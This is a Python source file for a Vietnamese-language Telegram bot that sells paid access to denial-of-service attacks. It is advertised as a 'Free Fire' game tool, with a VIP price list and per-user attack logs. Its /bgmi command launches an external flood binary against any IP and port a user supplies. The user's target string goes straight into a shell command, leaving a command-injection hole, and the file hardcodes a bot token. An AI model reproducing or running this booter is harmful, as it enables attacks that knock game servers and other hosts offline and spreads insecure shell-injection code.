#!/usr/bin/python3
# ╔══════════════════════════════════════════════════════════╗
# ║          🤖 CuongHackGames Bot - Free Fire Tool         ║
# ║          Telegram: @cuonghackgames1                      ║
# ╚══════════════════════════════════════════════════════════╝

import telebot
import subprocess
import datetime
import os

# ── Cấu hình ───────────────────────────────────────────────
BOT_TOKEN   = "8238006913:AAH5V30xBTMGAf1XFkSQQC3TUC73dKaTRKcI"
ADMIN_IDS   = ["6454123620"]
USER_FILE   = "users.txt"
LOG_FILE    = "log.txt"
MAX_TIME    = 180        # giây tối đa mỗi lần attack
COOLDOWN    = 300        # 5 phút cooldown (giây)
CHANNEL     = "t.me/cuonghackgames1"
CONTACT     = "@cuonghackgames1"

bot = telebot.TeleBot(BOT_TOKEN)

# ── Dữ liệu runtime ────────────────────────────────────────
bgmi_cooldown: dict = {}

# ╔══════════════════════════════════════════════════════════╗
# ║  HELPERS                                                 ║
# ╚══════════════════════════════════════════════════════════╝

def read_users() -> list:
    try:
        with open(USER_FILE, "r") as f:
            return [u.strip() for u in f.read().splitlines() if u.strip()]
    except FileNotFoundError:
        return []

def save_users(users: list):
    with open(USER_FILE, "w") as f:
        f.write("\n".join(users) + "\n" if users else "")

def log_attack(user_id: str, target: str, port: int, duration: int):
    """Ghi log attack theo dạng dễ đọc."""
    try:
        info     = bot.get_chat(user_id)
        username = f"@{info.username}" if info.username else f"ID:{user_id}"
    except Exception:
        username = f"ID:{user_id}"

    entry = (
        f"┌─────────────────────────────\n"
        f"│ 👤 User   : {username}\n"
        f"│ 🎯 Target : {target}\n"
        f"│ 🔌 Port   : {port}\n"
        f"│ ⏱ Time   : {duration}s\n"
        f"│ 🕐 At     : {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        f"└─────────────────────────────\n"
    )
    with open(LOG_FILE, "a") as f:
        f.write(entry)

def is_admin(uid: str) -> bool:
    return uid in ADMIN_IDS

def is_allowed(uid: str) -> bool:
    return uid in read_users() or is_admin(uid)

def header(title: str) -> str:
    return f"╔══════════════════════╗\n║  {title:<20}║\n╚══════════════════════╝\n"

# ╔══════════════════════════════════════════════════════════╗
# ║  /start                                                  ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["start"])
def cmd_start(message):
    name = message.from_user.first_name or "Bạn"
    bot.reply_to(message,
        f"╔══════════════════════════╗\n"
        f"║  👋 Xin chào, {name}!      \n"
        f"╚══════════════════════════╝\n\n"
        f"🤖 Đây là bot của CuongHackGames\n"
        f"📌 Gõ /help để xem danh sách lệnh\n"
        f"📢 Kênh: {CHANNEL}"
    )

# ╔══════════════════════════════════════════════════════════╗
# ║  /help                                                   ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["help"])
def cmd_help(message):
    bot.reply_to(message,
        f"{header('📋 Danh Sách Lệnh')}\n"
        f"👤 Lệnh thành viên:\n"
        f"  /bgmi  ‹ip› ‹port› ‹giây›  — Tấn công\n"
        f"  /mylogs                      — Log của bạn\n"
        f"  /id                          — Xem ID của bạn\n"
        f"  /rules                       — Nội quy\n"
        f"  /plan                        — Bảng giá\n\n"
        f"🔧 Lệnh admin:\n"
        f"  /admincmd                    — Xem lệnh admin\n\n"
        f"📢 Mua bot: {CONTACT}\n"
        f"📡 Kênh: {CHANNEL}"
    )

# ╔══════════════════════════════════════════════════════════╗
# ║  /rules                                                  ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["rules"])
def cmd_rules(message):
    name = message.from_user.first_name or "Bạn"
    bot.reply_to(message,
        f"{header('⚠️ Nội Quy Bot')}\n"
        f"Xin chào {name}, vui lòng tuân thủ:\n\n"
        f"1️⃣  Không spam attack liên tục\n"
        f"2️⃣  Không chạy 2 attack cùng lúc\n"
        f"3️⃣  Log được kiểm tra hàng ngày\n"
        f"4️⃣  Vi phạm → bị ban vĩnh viễn\n\n"
        f"✅ Chơi fair, dùng bền lâu 👍"
    )

# ╔══════════════════════════════════════════════════════════╗
# ║  /plan                                                   ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["plan"])
def cmd_plan(message):
    bot.reply_to(message,
        f"{header('💎 Bảng Giá VIP')}\n"
        f"🌟 Gói VIP:\n"
        f"  ⏱ Thời gian tấn công : 180 giây\n"
        f"  🔄 Cooldown           : 5 phút\n"
        f"  ⚡ Concurrent attacks : 3\n\n"
        f"💸 Giá:\n"
        f"  1 ngày  →  15.000đ\n"
        f"  3 ngày  →  40.000đ\n\n"
        f"📩 Liên hệ: {CONTACT}"
    )

# ╔══════════════════════════════════════════════════════════╗
# ║  /admincmd                                               ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["admincmd"])
def cmd_admincmd(message):
    if not is_admin(str(message.chat.id)):
        bot.reply_to(message, "❌ Chỉ admin mới xem được lệnh này.")
        return
    bot.reply_to(message,
        f"{header('🔧 Lệnh Admin')}\n"
        f"/add ‹userid›       — Thêm user\n"
        f"/remove ‹userid›    — Xóa user\n"
        f"/allusers           — Danh sách user\n"
        f"/logs               — Tải file log\n"
        f"/clearlogs          — Xóa log\n"
        f"/broadcast ‹nội dung› — Gửi thông báo\n"
    )

# ╔══════════════════════════════════════════════════════════╗
# ║  /id                                                     ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["id"])
def cmd_id(message):
    bot.reply_to(message, f"🆔 ID của bạn: `{message.chat.id}`", parse_mode="Markdown")

# ╔══════════════════════════════════════════════════════════╗
# ║  /bgmi  <ip> <port> <giây>                              ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["bgmi", "attack"])
def cmd_bgmi(message):
    uid = str(message.chat.id)

    if not is_allowed(uid):
        bot.reply_to(message, "❌ Bạn chưa được cấp quyền sử dụng lệnh này.")
        return

    # Cooldown (bỏ qua admin)
    if not is_admin(uid):
        last = bgmi_cooldown.get(uid)
        if last and (datetime.datetime.now() - last).total_seconds() < COOLDOWN:
            remain = COOLDOWN - int((datetime.datetime.now() - last).total_seconds())
            bot.reply_to(message,
                f"⏳ Vui lòng chờ thêm {remain} giây trước khi attack tiếp.")
            return
        bgmi_cooldown[uid] = datetime.datetime.now()

    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message,
            f"⚙️ Cú pháp: /bgmi ‹IP› ‹PORT› ‹GIÂY›\n"
            f"Ví dụ:  /bgmi 1.2.3.4 10001 60"
        )
        return

    target   = parts[1]
    try:
        port     = int(parts[2])
        duration = int(parts[3])
    except ValueError:
        bot.reply_to(message, "❌ Port và thời gian phải là số nguyên.")
        return

    if duration > MAX_TIME:
        bot.reply_to(message, f"❌ Thời gian tối đa cho phép là {MAX_TIME} giây.")
        return
    if not (1 <= port <= 65535):
        bot.reply_to(message, "❌ Port phải trong khoảng 1 – 65535.")
        return

    # Ghi log
    log_attack(uid, target, port, duration)

    # Thông báo bắt đầu
    name = message.from_user.username or message.from_user.first_name
    bot.reply_to(message,
        f"╔════════════════════════╗\n"
        f"║  🔥 ATTACK STARTED     ║\n"
        f"╚════════════════════════╝\n\n"
        f"👤 User   : @{name}\n"
        f"🎯 Target : {target}\n"
        f"🔌 Port   : {port}\n"
        f"⏱ Time   : {duration}s\n"
        f"🛠 Method : Free Fire\n"
    )

    # Chạy binary
    subprocess.run(f"./bgmi {target} {port} {duration} 200", shell=True)

    bot.reply_to(message,
        f"✅ Attack hoàn tất!\n"
        f"🎯 {target}:{port} trong {duration}s"
    )

# ╔══════════════════════════════════════════════════════════╗
# ║  /mylogs                                                 ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["mylogs"])
def cmd_mylogs(message):
    uid = str(message.chat.id)
    if not is_allowed(uid):
        bot.reply_to(message, "❌ Bạn chưa được cấp quyền."); return
    try:
        with open(LOG_FILE, "r") as f:
            lines = f.read()
        # Lọc block log có ID này
        blocks = [b for b in lines.split("┌") if f"ID:{uid}" in b or
                  (bot.get_chat(uid).username and
                   f"@{bot.get_chat(uid).username}" in b)]
        if blocks:
            preview = "┌" + "┌".join(blocks[-5:])  # 5 log gần nhất
            bot.reply_to(message, f"📋 5 log gần nhất của bạn:\n\n{preview}")
        else:
            bot.reply_to(message, "📭 Bạn chưa có log nào.")
    except FileNotFoundError:
        bot.reply_to(message, "📭 Chưa có log nào.")

# ╔══════════════════════════════════════════════════════════╗
# ║  ADMIN: /add                                             ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["add"])
def cmd_add(message):
    uid = str(message.chat.id)
    if not is_admin(uid):
        bot.reply_to(message, "❌ Chỉ admin mới dùng được lệnh này."); return
    parts = message.text.split()
    if len(parts) < 2:
        bot.reply_to(message, "⚙️ Cú pháp: /add ‹userid›"); return
    target = parts[1].strip()
    users  = read_users()
    if target in users:
        bot.reply_to(message, f"⚠️ User `{target}` đã tồn tại.", parse_mode="Markdown")
    else:
        users.append(target)
        save_users(users)
        bot.reply_to(message, f"✅ Đã thêm user `{target}` thành công.", parse_mode="Markdown")

# ╔══════════════════════════════════════════════════════════╗
# ║  ADMIN: /remove                                          ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["remove"])
def cmd_remove(message):
    uid = str(message.chat.id)
    if not is_admin(uid):
        bot.reply_to(message, "❌ Chỉ admin mới dùng được lệnh này."); return
    parts = message.text.split()
    if len(parts) < 2:
        bot.reply_to(message, "⚙️ Cú pháp: /remove ‹userid›"); return
    target = parts[1].strip()
    users  = read_users()
    if target not in users:
        bot.reply_to(message, f"❌ Không tìm thấy user `{target}`.", parse_mode="Markdown")
    else:
        users.remove(target)
        save_users(users)
        bot.reply_to(message, f"✅ Đã xóa user `{target}`.", parse_mode="Markdown")

# ╔══════════════════════════════════════════════════════════╗
# ║  ADMIN: /allusers                                        ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["allusers"])
def cmd_allusers(message):
    uid = str(message.chat.id)
    if not is_admin(uid):
        bot.reply_to(message, "❌ Chỉ admin mới dùng được lệnh này."); return
    users = read_users()
    if not users:
        bot.reply_to(message, "📭 Chưa có user nào được cấp quyền."); return
    lines = []
    for i, u in enumerate(users, 1):
        try:
            info = bot.get_chat(int(u))
            name = f"@{info.username}" if info.username else info.first_name
        except Exception:
            name = "?"
        lines.append(f"  {i:2}. {name} (ID: {u})")
    bot.reply_to(message,
        f"{header('👥 Danh Sách User')}\n" + "\n".join(lines)
    )

# ╔══════════════════════════════════════════════════════════╗
# ║  ADMIN: /logs                                            ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["logs"])
def cmd_logs(message):
    uid = str(message.chat.id)
    if not is_admin(uid):
        bot.reply_to(message, "❌ Chỉ admin mới dùng được lệnh này."); return
    if os.path.exists(LOG_FILE) and os.stat(LOG_FILE).st_size > 0:
        with open(LOG_FILE, "rb") as f:
            bot.send_document(message.chat.id, f, caption="📋 File log đầy đủ")
    else:
        bot.reply_to(message, "📭 Chưa có log nào.")

# ╔══════════════════════════════════════════════════════════╗
# ║  ADMIN: /clearlogs                                       ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["clearlogs"])
def cmd_clearlogs(message):
    uid = str(message.chat.id)
    if not is_admin(uid):
        bot.reply_to(message, "❌ Chỉ admin mới dùng được lệnh này."); return
    try:
        with open(LOG_FILE, "r+") as f:
            if f.read().strip():
                f.seek(0); f.truncate()
                bot.reply_to(message, "✅ Đã xóa toàn bộ log.")
            else:
                bot.reply_to(message, "📭 Log đã trống rồi.")
    except FileNotFoundError:
        bot.reply_to(message, "📭 Không tìm thấy file log.")

# ╔══════════════════════════════════════════════════════════╗
# ║  ADMIN: /broadcast                                       ║
# ╚══════════════════════════════════════════════════════════╝
@bot.message_handler(commands=["broadcast"])
def cmd_broadcast(message):
    uid = str(message.chat.id)
    if not is_admin(uid):
        bot.reply_to(message, "❌ Chỉ admin mới dùng được lệnh này."); return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, "⚙️ Cú pháp: /broadcast ‹nội dung›"); return
    content = (
        f"📢 Thông báo từ Admin:\n"
        f"─────────────────────\n"
        f"{parts[1]}\n"
        f"─────────────────────\n"
        f"📡 {CHANNEL}"
    )
    users = read_users()
    ok = fail = 0
    for u in users:
        try:
            bot.send_message(u, content)
            ok += 1
        except Exception:
            fail += 1
    bot.reply_to(message, f"✅ Gửi thành công: {ok}\n❌ Thất bại: {fail}")

# ── Khởi động ──────────────────────────────────────────────
print("🤖 Bot đang chạy...")
bot.polling(none_stop=True, interval=0, timeout=30)
